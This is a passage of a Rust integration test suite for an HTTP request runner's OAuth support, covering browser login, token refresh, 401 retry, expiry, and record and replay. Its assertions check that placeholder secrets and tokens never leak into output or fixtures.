        "405 callback should not stop the listener"
    );

    let (exit, out, err) = proc.finish();
    assert_eq!(exit, Some(1), "stdout: {out}\nstderr: {err}");
    assert!(out.contains("timed out"), "{out}");
    assert_eq!(server.request_count(), 0, "{:?}", server.requests());
    assert!(!out.contains(&state), "state leaked: {out}");
    assert!(!err.replace(&authorize_url, "").contains(&state), "{err}");
    let elapsed = started.elapsed();
    assert!(
        elapsed >= Duration::from_millis(800) && elapsed < Duration::from_secs(10),
        "{elapsed:?}"
    );
    assert_listener_closed(&authorize.callback_addr, "timeout");
}

#[test]
fn oauth_browser_token_failures_do_not_leak_response_bodies() {
    let cases = [
        (
            "denied",
            "OAuth token request failed with HTTP 400",
            "oauth-denied-body-marker-444",
        ),
        (
            "badjson",
            "OAuth token response is not valid JSON",
            "oauth-badjson-marker-555",
        ),
        (
            "missing",
            "OAuth token response missing `access_token`",
            "oauth-missing-marker-666",
        ),
    ];
    for (mode, expected, marker) in cases {
        let dir = TestDir::new(&format!("oauth-browser-token-{mode}"));
        let server = TestServer::start();
        let base = server.base();
        let code = format!("browser-code-{mode}");
        dir.write(
            "login.http",
            &format!(
                "\
@base = {base}
# @name browser-login
# @oauth browser {{{{base}}}}/oauth/token/{mode} authorize_url={{{{base}}}}/authorize?x=1 client_id=c
GET {{{{base}}}}/oauth/protected
"
            ),
        );
        let proc = OAuthProcess::start(
            dir.path(),
            &["run", "login.http", "--no-browser", "--json"],
            &[],
        );
        let authorize_url = proc.read_authorize_url();
        let authorize = inspect_authorize_url(&authorize_url);
        let state = authorize.params.get("state").cloned().unwrap();
        let (status, _, callback_body) = callback_request(
            &authorize.callback_addr,
            &format!("/callback?code={code}&state={state}"),
        );
        assert_eq!(status, 200, "{mode}: {callback_body}");
        let (exit, out, err) = proc.finish();
        assert_eq!(exit, Some(1), "{mode}: stdout {out}\nstderr {err}");
        let doc: Value = serde_json::from_str(&out).unwrap();
        assert_eq!(doc["results"][0]["error"], expected, "{mode}");
        assert!(doc["results"][0].get("response").is_none(), "{mode}");
        let rest_err = err.replace(&authorize_url, "");
        for leak in [marker, code.as_str(), state.as_str()] {
            assert!(!out.contains(leak), "{mode}: stdout leaked {leak}: {out}");
            assert!(
                !rest_err.contains(leak),
                "{mode}: stderr leaked {leak}: {rest_err}"
            );
        }
        let requests = server.requests();
        assert_eq!(requests.len(), 1, "{mode}: {requests:?}");
        assert_eq!(requests[0].target, format!("/oauth/token/{mode}"), "{mode}");
        let form = form_pairs(&requests[0].body);
        assert_eq!(form.get("code").map(String::as_str), Some(code.as_str()));
        assert!(form.contains_key("code_verifier"), "{mode}");
        assert_eq!(
            form.get("redirect_uri").map(String::as_str),
            Some(authorize.redirect_uri.as_str())
        );
        assert_listener_closed(&authorize.callback_addr, mode);
    }
}

#[test]
fn oauth_browser_omits_optional_client_secret_and_scope() {
    let dir = TestDir::new("oauth-browser-optional");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "login.http",
        &format!(
            "\
@base = {base}
# @name browser-login
# @oauth browser {{{{base}}}}/oauth/token authorize_url={{{{base}}}}/authorize client_id=c
GET {{{{base}}}}/oauth/protected
"
        ),
    );
    let proc = OAuthProcess::start(dir.path(), &["run", "login.http", "--no-browser"], &[]);
    let authorize_url = proc.read_authorize_url();
    let authorize = inspect_authorize_url(&authorize_url);
    assert!(!authorize.params.contains_key("scope"), "{authorize_url}");
    assert!(
        !authorize.params.contains_key("client_secret"),
        "{authorize_url}"
    );
    let state = authorize.params.get("state").cloned().unwrap();
    let (status, _, body) = callback_request(
        &authorize.callback_addr,
        &format!("/callback?code=opt-code&state={state}"),
    );
    assert_eq!(status, 200, "{body}");
    let (exit, out, err) = proc.finish();
    assert_eq!(exit, Some(0), "stdout: {out}\nstderr: {err}");
    let requests = server.requests();
    let token_request = requests
        .iter()
        .find(|request| request.target == "/oauth/token")
        .unwrap_or_else(|| panic!("missing token request: {requests:?}"));
    let form = form_pairs(&token_request.body);
    assert_eq!(
        form.get("grant_type").map(String::as_str),
        Some("authorization_code")
    );
    assert_eq!(form.get("code").map(String::as_str), Some("opt-code"));
    assert!(!form.contains_key("client_secret"), "{form:?}");
    assert!(!form.contains_key("scope"), "{form:?}");
    let target = requests
        .iter()
        .find(|request| request.target == "/oauth/protected")
        .expect("target request");
    assert_eq!(
        target.headers.get("authorization").map(String::as_str),
        Some("Bearer oauth-bearer-token-7c3d")
    );
    assert!(!out.contains("oauth-bearer-token-7c3d"), "{out}");
    assert!(!err.contains("oauth-bearer-token-7c3d"), "{err}");
}

#[test]
fn oauth_browser_explicit_authorization_skips_flow_and_listener() {
    let dir = TestDir::new("oauth-browser-explicit");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "skip.http",
        &format!(
            "\
# @name explicit
# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize?x=1 client_id=c client_secret={{{{secret:browsernever_7f3a}}}}
GET {base}/oauth/browser/protected
Authorization: Bearer explicit-manual-token
"
        ),
    );
    let out = suzi(dir.path(), &["run", "skip.http", "--no-browser", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(stderr(&out).is_empty(), "stderr: {}", stderr(&out));
    let requests = server.requests();
    assert_eq!(requests.len(), 1, "{requests:?}");
    assert_eq!(requests[0].target, "/oauth/browser/protected");
    assert_eq!(
        requests[0].headers.get("authorization").map(String::as_str),
        Some("Bearer explicit-manual-token")
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200);
}

#[test]
fn oauth_browser_dry_run_skips_flow_and_listener() {
    let dir = TestDir::new("oauth-browser-dry");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "dry.http",
        &format!(
            "\
# @name browser-dry
# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize?x=1 client_id=c client_secret={{{{secret:oauth_browser_dry_never_set}}}}
GET {base}/oauth/browser/protected?auto=1
"
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "dry.http", "--dry-run", "--no-browser", "--json"],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(stderr(&out).is_empty(), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 0);
    let text = stdout(&out);
    assert!(!text.contains("Bearer"), "{text}");
    assert!(!text.contains("oauth_browser_dry_never_set"), "{text}");
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], Value::Null);
    assert!(doc["results"][0].get("response").is_none());
    assert_eq!(
        doc["results"][0]["url"],
        format!("{base}/oauth/browser/protected?auto=1")
    );
}

#[test]
fn oauth_browser_replay_skips_flow_and_records_only_target_response() {
    let dir = TestDir::new("oauth-browser-replay");
    let server = TestServer::start();
    let base = server.base();
    let client_secret = "browser-replay-secret-6e2f";
    let access_token = "oauth-browser-access-token-8a7b";
    let refresh_token = "oauth-browser-refresh-token-9a8b";
    dir.write(
        "login.http",
        &format!(
            "\
@base = {base}
# @name browser-login
# @assert status == 200
# @oauth browser {{{{base}}}}/oauth/browser/token authorize_url={{{{base}}}}/authorize?x=1 client_id=c client_secret={{{{secret:browser_replay_secret}}}}
GET {{{{base}}}}/oauth/protected
"
        ),
    );
    let proc = OAuthProcess::start(
        dir.path(),
        &[
            "run",
            "login.http",
            "--no-browser",
            "--json",
            "--record",
            "fixtures",
        ],
        &[("SUZI_SECRET_BROWSER_REPLAY_SECRET", client_secret)],
    );
    let authorize_url = proc.read_authorize_url();
    let authorize = inspect_authorize_url(&authorize_url);
    let state = authorize.params.get("state").cloned().unwrap();
    let (status, _, body) = callback_request(
        &authorize.callback_addr,
        &format!("/callback?code=record-code&state={state}"),
    );
    assert_eq!(status, 200, "{body}");
    let (exit, out, err) = proc.finish();
    assert_eq!(exit, Some(0), "stdout: {out}\nstderr: {err}");
    assert!(!out.contains(access_token), "{out}");
    assert!(!out.contains(refresh_token), "{out}");
    assert!(!out.contains(client_secret), "{out}");

    let fixture_dir = dir.path().join("fixtures");
    let fixtures: Vec<_> = fs::read_dir(&fixture_dir)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    assert_eq!(
        fixtures.len(),
        1,
        "expected only target fixture: {fixtures:?}"
    );
    let fixture: Value = serde_json::from_str(&fs::read_to_string(&fixtures[0]).unwrap()).unwrap();
    assert_eq!(fixture["name"], "browser-login");
    assert_eq!(fixture["method"], "GET");
    assert_eq!(fixture["status"], 200);
    assert_eq!(fixture["url"], format!("{base}/oauth/protected"));
    let requests = server.requests();
    assert_eq!(
        requests
            .iter()
            .filter(|request| request.target == "/oauth/browser/token")
            .count(),
        1
    );
    assert_eq!(
        requests
            .iter()
            .filter(|request| request.target == "/oauth/protected")
            .count(),
        1
    );
    let recorded = server.request_count();

    let out = suzi(
        dir.path(),
        &["run", "login.http", "--replay", "fixtures", "--json"],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(
        stderr(&out).is_empty(),
        "replay must skip the OAuth flow: {}",
        stderr(&out)
    );
    assert_eq!(
        server.request_count(),
        recorded,
        "replay must not send requests"
    );
    let text = stdout(&out);
    assert!(!text.contains(access_token), "{text}");
    assert!(!text.contains(refresh_token), "{text}");
    assert!(!text.contains(client_secret), "{text}");
    assert!(!text.contains(&state), "{text}");
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["headers"]["x-oauth-seen"],
        "Bearer ***"
    );
    let response_body = doc["results"][0]["response"]["body"].as_str().unwrap();
    assert!(
        response_body.contains("\"seen\":\"Bearer ***\""),
        "{response_body}"
    );
}

#[test]
fn oauth_browser_parse_errors_and_cli_timeout_validation_exit_2() {
    let dir = TestDir::new("oauth-browser-parse");
    let server = TestServer::start();
    let base = server.base();
    let cases = [
        (
            format!(
                "# @oauth browser {base}/oauth/browser/token client_id=c\nGET {base}/oauth/browser/protected\n"
            ),
            "malformed @oauth",
        ),
        (
            format!(
                "# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize client_id=c extra=1\nGET {base}/oauth/browser/protected\n"
            ),
            "malformed @oauth",
        ),
        (
            format!(
                "# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize authorize_url={base}/auth client_id=c\nGET {base}/oauth/browser/protected\n"
            ),
            "malformed @oauth",
        ),
        (
            format!(
                "# @oauth browser {base}/oauth/browser/token authorize_url=/authorize client_id=c\nGET {base}/oauth/browser/protected\n"
            ),
            "malformed @oauth",
        ),
        (
            format!(
                "# @oauth browser {base}/oauth/browser/token authorize_url=ftp://id.example/authorize client_id=c\nGET {base}/oauth/browser/protected\n"
            ),
            "malformed @oauth",
        ),
        (
            format!(
                "# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize client_id=c\n# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize client_id=c\nGET {base}/oauth/browser/protected\n"
            ),
            "duplicate @oauth directive",
        ),
        (
            format!(
                "# @oauth browser /token authorize_url={base}/authorize client_id=c\nGET {base}/oauth/browser/protected\n"
            ),
            "malformed @oauth",
        ),
    ];
    for (index, (source, needle)) in cases.iter().enumerate() {
        dir.write("bad.http", source);
        let out = suzi(dir.path(), &["run", "bad.http", "--no-browser", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(2),
            "case {index}: stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(stdout(&out).is_empty(), "case {index}: {}", stdout(&out));
        let err = stderr(&out);
        assert!(
            err.contains("bad.http:") && err.contains(needle),
            "case {index}: {err}"
        );
        assert_eq!(server.request_count(), 0, "case {index}");
    }

    dir.write(
        "ok.http",
        &format!("# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize client_id=c\nGET {base}/oauth/browser/protected\n"),
    );
    for value in ["0", "abc", "18446744073709551615"] {
        let out = suzi(
            dir.path(),
            &[
                "run",
                "ok.http",
                "--no-browser",
                "--oauth-login-timeout",
                value,
            ],
        );
        assert_eq!(
            out.status.code(),
            Some(2),
            "timeout {value}: stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        assert!(
            stderr(&out).contains("oauth"),
            "timeout {value}: {}",
            stderr(&out)
        );
        assert_eq!(server.request_count(), 0, "timeout {value}");
    }

    dir.write(
        "resolved.http",
        &format!(
            "\
@base = {base}
@bad_auth = /not-a-url
# @oauth browser {{{{base}}}}/oauth/browser/token authorize_url={{{{bad_auth}}}} client_id=c
GET {{{{base}}}}/oauth/browser/protected
"
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "resolved.http", "--no-browser", "--json"],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(
        stderr(&out).is_empty(),
        "no URL should be printed: {}",
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], Value::Null);
    assert!(
        doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("OAuth authorization URL"),
        "{doc}"
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn oauth_expiry_prerefreshes_client_credentials_and_reuses_renewed_token() {
    let dir = TestDir::new("oauth-expiry-prerefresh");
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"cc-access-1","expires_in":1,"token_only":"cc-token-only-1"}"#,
        ),
        script_response(200, r#"{"step":1}"#),
        script_response(
            200,
            r#"{"access_token":"cc-access-2","expires_in":3600,"token_only":"cc-token-only-2"}"#,
        ),
        script_response(200, r#"{"step":2}"#),
        script_response(200, r#"{"step":3}"#),
    ]);
    let base = server.base();
    let secret = "cc-client-secret-4a7e";
    dir.write(
        "three.http",
        &format!(
            "\
# @name expiry-first
# @oauth client_credentials {base}/token client_id=cc-client client_secret={{{{secret:oauth_cc_secret}}}}
# @assert status == 200
GET {base}/protected?n=1
###
# @name expiry-second
# @oauth client_credentials {base}/token client_id=cc-client client_secret={{{{secret:oauth_cc_secret}}}}
# @assert status == 200
GET {base}/protected?n=2
###
# @name expiry-third
# @oauth client_credentials {base}/token client_id=cc-client client_secret={{{{secret:oauth_cc_secret}}}}
# @assert status == 200
GET {base}/protected?n=3
"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "three.http", "--json"],
        &[("SUZI_SECRET_OAUTH_CC_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 5);
    for index in [0usize, 2] {
        assert_eq!(requests[index].method, "POST");
        assert_eq!(requests[index].target, "/token");
        let form = form_pairs(&requests[index].body);
        assert_eq!(
            form.get("grant_type").map(String::as_str),
            Some("client_credentials")
        );
        assert_eq!(form.get("client_id").map(String::as_str), Some("cc-client"));
        assert_eq!(form.get("client_secret").map(String::as_str), Some(secret));
        assert!(!form.contains_key("refresh_token"), "{form:?}");
    }
    assert_eq!(requests[1].target, "/protected?n=1");
    assert_eq!(
        requests[1].headers.get("authorization").map(String::as_str),
        Some("Bearer cc-access-1")
    );
    assert_eq!(requests[3].target, "/protected?n=2");
    assert_eq!(
        requests[3].headers.get("authorization").map(String::as_str),
        Some("Bearer cc-access-2")
    );
    assert_eq!(requests[4].target, "/protected?n=3");
    assert_eq!(
        requests[4].headers.get("authorization").map(String::as_str),
        Some("Bearer cc-access-2")
    );

    let doc = json(&out);
    assert_eq!(doc["summary"]["total"], 3);
    assert_eq!(doc["summary"]["passed"], 3);
    assert_eq!(doc["summary"]["failed"], 0);
    for result in doc["results"].as_array().unwrap() {
        assert_eq!(result["status"], 200);
    }
    assert_no_leaks(
        &out,
        &[
            secret,
            "cc-access-1",
            "cc-access-2",
            "cc-token-only-1",
            "cc-token-only-2",
        ],
        "expiry pre-refresh",
    );
}

#[test]
fn oauth_401_refreshes_once_and_retries_with_rotated_refresh_token_and_body() {
    let dir = TestDir::new("oauth-401-rotate-record");
    let payload: Vec<u8> = b"\x00refresh-retry-body\xff".to_vec();
    fs::write(dir.path().join("payload.bin"), &payload).unwrap();
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"rt-access-1","refresh_token":"rt-refresh-1","expires_in":3600,"token_only":"rt-token-only-1"}"#,
        ),
        script_response(401, r#"{"intermediate":"rt-intermediate-1"}"#),
        script_response(
            200,
            r#"{"access_token":"rt-access-2","refresh_token":"rt-refresh-2","expires_in":3600,"token_only":"rt-token-only-2"}"#,
        ),
        script_response(200, r#"{"final":"final-one","echo":"rt-access-2"}"#),
        script_response(401, r#"{"intermediate":"rt-intermediate-2"}"#),
        script_response(
            200,
            r#"{"access_token":"rt-access-3","refresh_token":"rt-refresh-3","expires_in":3600,"token_only":"rt-token-only-3"}"#,
        ),
        script_response(200, r#"{"final":"final-two","echo":"rt-access-3"}"#),
    ]);
    let base = server.base();
    let secret = "rt-client-secret-9c2f";
    let original_refresh = "rt-original-refresh-5b1e";
    dir.write(
        "rotate.http",
        &format!(
            "\
@scope = read write
# @name rotate-post
# @body-file payload.bin
# @oauth refresh_token {base}/token client_id=rt-client client_secret={{{{secret:oauth_rt_secret}}}} refresh_token={{{{secret:oauth_rt_refresh}}}} scope={{{{scope}}}}
# @assert status == 200
# @assert jsonpath $.final == final-one
POST {base}/protected?step=1
###
# @name rotate-get
# @oauth refresh_token {base}/token client_id=rt-client client_secret={{{{secret:oauth_rt_secret}}}} refresh_token={{{{secret:oauth_rt_refresh}}}} scope={{{{scope}}}}
# @assert status == 200
# @assert jsonpath $.final == final-two
GET {base}/protected?step=2
"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "rotate.http", "--record", "fixtures", "--json"],
        &[
            ("SUZI_SECRET_OAUTH_RT_SECRET", secret),
            ("SUZI_SECRET_OAUTH_RT_REFRESH", original_refresh),
        ],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 7);
    for (index, expected_refresh) in [
        (0usize, original_refresh),
        (2usize, "rt-refresh-1"),
        (5usize, "rt-refresh-2"),
    ] {
        assert_eq!(requests[index].method, "POST");
        assert_eq!(requests[index].target, "/token");
        let form = form_pairs(&requests[index].body);
        assert_eq!(
            form.get("grant_type").map(String::as_str),
            Some("refresh_token")
        );
        assert_eq!(form.get("client_id").map(String::as_str), Some("rt-client"));
        assert_eq!(form.get("client_secret").map(String::as_str), Some(secret));
        assert_eq!(
            form.get("refresh_token").map(String::as_str),
            Some(expected_refresh)
        );
        assert_eq!(form.get("scope").map(String::as_str), Some("read write"));
    }
    for index in [1usize, 3] {
        assert_eq!(requests[index].method, "POST");
        assert_eq!(requests[index].target, "/protected?step=1");
        assert_eq!(requests[index].body_bytes, payload);
    }
    assert_eq!(requests[4].method, "GET");
    assert_eq!(requests[4].target, "/protected?step=2");
    assert_eq!(requests[6].method, "GET");
    assert_eq!(requests[6].target, "/protected?step=2");
    for (index, expected) in [
        (1usize, "Bearer rt-access-1"),
        (3usize, "Bearer rt-access-2"),
        (4usize, "Bearer rt-access-2"),
        (6usize, "Bearer rt-access-3"),
    ] {
        assert_eq!(
            requests[index]
                .headers
                .get("authorization")
                .map(String::as_str),
            Some(expected)
        );
    }

    let doc = json(&out);
    assert_eq!(doc["summary"]["total"], 2);
    assert_eq!(doc["summary"]["passed"], 2);
    assert_eq!(doc["summary"]["failed"], 0);
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(doc["results"][1]["status"], 200);
    let first_body = doc["results"][0]["response"]["body"].as_str().unwrap();
    assert!(first_body.contains("final-one"), "{first_body}");
    assert!(first_body.contains("***"), "{first_body}");
    assert!(!first_body.contains("rt-intermediate-1"), "{first_body}");
    let second_body = doc["results"][1]["response"]["body"].as_str().unwrap();
    assert!(second_body.contains("final-two"), "{second_body}");
    assert!(second_body.contains("***"), "{second_body}");
    assert!(!second_body.contains("rt-intermediate-2"), "{second_body}");

    let fixture_dir = dir.path().join("fixtures");
    let fixtures: Vec<Value> = fs::read_dir(&fixture_dir)
        .unwrap()
        .map(|entry| {
            serde_json::from_str(&fs::read_to_string(entry.unwrap().path()).unwrap()).unwrap()
        })
        .collect();
    assert_eq!(fixtures.len(), 2);
    for (name, final_marker, intermediate_marker) in [
        ("rotate-post", "final-one", "rt-intermediate-1"),
        ("rotate-get", "final-two", "rt-intermediate-2"),
    ] {
        let fixture = fixtures
            .iter()
            .find(|fixture| fixture["name"] == name)
            .unwrap_or_else(|| panic!("missing fixture {name}"));
        assert_eq!(fixture["status"], 200, "{fixture}");
        let body = fixture["body"].as_str().unwrap();
        assert!(body.contains(final_marker), "{fixture}");
        assert!(!body.contains(intermediate_marker), "{fixture}");
    }

    assert_no_leaks(
        &out,
        &[
            secret,
            original_refresh,
            "rt-access-1",
            "rt-access-2",
            "rt-access-3",
            "rt-refresh-1",
            "rt-refresh-2",
            "rt-refresh-3",
            "rt-token-only-1",
            "rt-token-only-2",
            "rt-token-only-3",
            "rt-intermediate-1",
            "rt-intermediate-2",
        ],
        "401 rotate record",
    );
}

#[test]
fn oauth_retried_401_is_returned_for_assertions_without_another_retry() {
    let dir = TestDir::new("oauth-401-still-401");
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"retry-access-1","expires_in":3600,"token_only":"retry-token-only-1"}"#,
        ),
        script_response(401, r#"{"phase":"first-401"}"#),
        script_response(
            200,
            r#"{"access_token":"retry-access-2","expires_in":3600,"token_only":"retry-token-only-2"}"#,
        ),
        script_response(401, r#"{"phase":"final-401"}"#),
    ]);
    let base = server.base();
    let secret = "retry-client-secret-8e3b";
    dir.write(
        "still401.http",
        &format!(
            "\
# @oauth client_credentials {base}/token client_id=retry-client client_secret={{{{secret:oauth_retry_secret}}}}
# @assert status == 401
# @assert jsonpath $.phase == final-401
GET {base}/protected
"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "still401.http", "--json"],
        &[("SUZI_SECRET_OAUTH_RETRY_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 4);
    assert_eq!(requests[0].target, "/token");
    assert_eq!(requests[1].target, "/protected");
    assert_eq!(requests[2].target, "/token");
    assert_eq!(requests[3].target, "/protected");
    assert_eq!(
        requests[1].headers.get("authorization").map(String::as_str),
        Some("Bearer retry-access-1")
    );
    assert_eq!(
        requests[3].headers.get("authorization").map(String::as_str),
        Some("Bearer retry-access-2")
    );
    let refresh_form = form_pairs(&requests[2].body);
    assert_eq!(
        refresh_form.get("grant_type").map(String::as_str),
        Some("client_credentials")
    );

    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 401);
    assert_eq!(doc["results"][0]["assertions"].as_array().unwrap().len(), 2);
    assert_eq!(doc["results"][0]["assertions"][0]["passed"], true);
    assert_eq!(doc["results"][0]["assertions"][1]["passed"], true);
    let body = doc["results"][0]["response"]["body"].as_str().unwrap();
    assert!(body.contains("final-401"), "{body}");
    assert!(!body.contains("first-401"), "{body}");
    assert_no_leaks(
        &out,
        &[
            secret,
            "retry-access-1",
            "retry-access-2",
            "retry-token-only-1",
            "retry-token-only-2",
            "first-401",
        ],
        "still 401",
    );
}

#[test]
fn oauth_explicit_authorization_and_flow_without_refresh_token_do_not_retry_401() {
    let explicit_dir = TestDir::new("oauth-no-retry-explicit");
    let explicit_server =
        ScriptServer::start(vec![script_response(401, r#"{"phase":"manual-401"}"#)]);
    let explicit_base = explicit_server.base();
    explicit_dir.write(
        "manual.http",
        &format!(
            "\
# @oauth client_credentials {explicit_base}/token client_id=manual-client client_secret={{{{secret:oauth_manual_never_set}}}}
# @assert status == 401
GET {explicit_base}/protected
Authorization: Bearer manual-token
"
        ),
    );
    let out = suzi(explicit_dir.path(), &["run", "manual.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let requests = explicit_server.requests();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].target, "/protected");
    assert_eq!(
        requests[0].headers.get("authorization").map(String::as_str),
        Some("Bearer manual-token")
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 401);
    assert!(
        doc["results"][0]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("manual-401")
    );
    assert_no_leaks(&out, &["oauth_manual_never_set"], "explicit auth no retry");

    let no_refresh_dir = TestDir::new("oauth-no-retry-no-refresh");
    let no_refresh_server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"norefresh-access","expires_in":3600,"token_only":"norefresh-token-only"}"#,
        ),
        script_response(401, r#"{"phase":"no-refresh-401"}"#),
    ]);
    let no_refresh_base = no_refresh_server.base();
    no_refresh_dir.write(
        "authcode.http",
        &format!(
            "\
# @oauth authorization_code {no_refresh_base}/token client_id=norefresh-client code=norefresh-code redirect_uri=http://127.0.0.1/callback
# @assert status == 401
# @assert jsonpath $.phase == \"no-refresh-401\"
GET {no_refresh_base}/protected
"
        ),
    );
    let out = suzi(no_refresh_dir.path(), &["run", "authcode.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let requests = no_refresh_server.requests();
    assert_eq!(requests.len(), 2);
    assert_eq!(requests[0].target, "/token");
    let form = form_pairs(&requests[0].body);
    assert_eq!(
        form.get("grant_type").map(String::as_str),
        Some("authorization_code")
    );
    assert_eq!(form.get("code").map(String::as_str), Some("norefresh-code"));
    assert_eq!(
        form.get("redirect_uri").map(String::as_str),
        Some("http://127.0.0.1/callback")
    );
    assert_eq!(requests[1].target, "/protected");
    assert_eq!(
        requests[1].headers.get("authorization").map(String::as_str),
        Some("Bearer norefresh-access")
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 401);
    assert_eq!(doc["results"][0]["assertions"][0]["passed"], true);
    assert_eq!(doc["results"][0]["assertions"][1]["passed"], true);
    assert_no_leaks(
        &out,
        &["norefresh-access", "norefresh-token-only"],
        "no refresh token no retry",
    );
}

#[test]
fn oauth_expired_token_without_refresh_path_fails_before_target_send() {
    let dir = TestDir::new("oauth-expired-no-refresh");
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"exp-access","expires_in":1,"token_only":"exp-token-only"}"#,
        ),
        script_response(200, r#"{"step":1}"#),
    ]);
    let base = server.base();
    let secret = "exp-client-secret-6d4a";
    dir.write(
        "expired.http",
        &format!(
            "\
# @name expired-first
# @oauth authorization_code {base}/token client_id=exp-client client_secret={{{{secret:oauth_exp_secret}}}} code=exp-code redirect_uri=http://127.0.0.1/callback
# @assert status == 200
GET {base}/protected?n=1
###
# @name expired-second
# @oauth authorization_code {base}/token client_id=exp-client client_secret={{{{secret:oauth_exp_secret}}}} code=exp-code redirect_uri=http://127.0.0.1/callback
# @assert status == 200
GET {base}/protected?n=2
"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "expired.http", "--json"],
        &[("SUZI_SECRET_OAUTH_EXP_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}\nstderr: {}",
        stdout(&out),
        stderr(&out)
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 2);
    assert_eq!(requests[0].target, "/token");
    assert_eq!(requests[1].target, "/protected?n=1");

    let doc = json(&out);
    assert_eq!(doc["summary"]["total"], 2);
    assert_eq!(doc["summary"]["passed"], 1);
    assert_eq!(doc["summary"]["failed"], 1);
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(doc["results"][1]["status"], Value::Null);
    let error = doc["results"][1]["error"].as_str().unwrap();
    assert!(
        error.contains("OAuth token expired and cannot be refreshed"),
        "{error}"
    );
    assert!(doc["results"][1].get("response").is_none(), "{doc}");
    assert_no_leaks(
        &out,
        &[secret, "exp-access", "exp-token-only"],
        "expired no refresh",
    );
}

#[test]
fn oauth_refresh_without_new_refresh_token_keeps_original_for_later_refresh() {
    let dir = TestDir::new("oauth-refresh-keep-old");
    let server = ScriptServer::start(vec![
        script_response(
            200,
            r#"{"access_token":"keep-access-1","expires_in":1,"token_only":"keep-token-only-1"}"#,
        ),
        script_response(200, r#"{"step":1}"#),
        script_response(
            200,
            r#"{"access_token":"keep-access-2","expires_in":1,"token_only":"keep-token-only-2"}"#,
        ),
        script_response(200, r#"{"step":2}"#),
        script_response(
            200,
            r#"{"access_token":"keep-access-3","expires_in":3600,"token_only":"keep-token-only-3"}"#,
        ),
        script_response(200, r#"{"step":3}"#),
    ]);
    let base = server.base();
    let secret = "keep-client-secret-1f9c";
    let original_refresh = "keep-original-refresh-7b2d";
    dir.write(
        "keep.http",
        &format!(
            "\
# @oauth refresh_token {base}/token client_id=keep-client client_secret={{{{secret:oauth_keep_secret}}}} refresh_token={{{{secret:oauth_keep_refresh}}}}
# @assert status == 200
GET {base}/protected?n=1
###
# @oauth refresh_token {base}/token client_id=keep-client client_secret={{{{secret:oauth_keep_secret}}}} refresh_token={{{{secret:oauth_keep_refresh}}}}
# @assert status == 200
GET {base}/protected?n=2
###
# @oauth refresh_token {base}/token client_id=keep-client client_secret={{{{secret:oauth_keep_secret}}}} refresh_token={{{{secret:oauth_keep_refresh}}}}
# @assert status == 200
GET {base}/protected?n=3
"
        ),
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "keep.http", "--json"],
        &[
            ("SUZI_SECRET_OAUTH_KEEP_SECRET", secret),
            ("SUZI_SECRET_OAUTH_KEEP_REFRESH", original_refresh),
        ],
    );
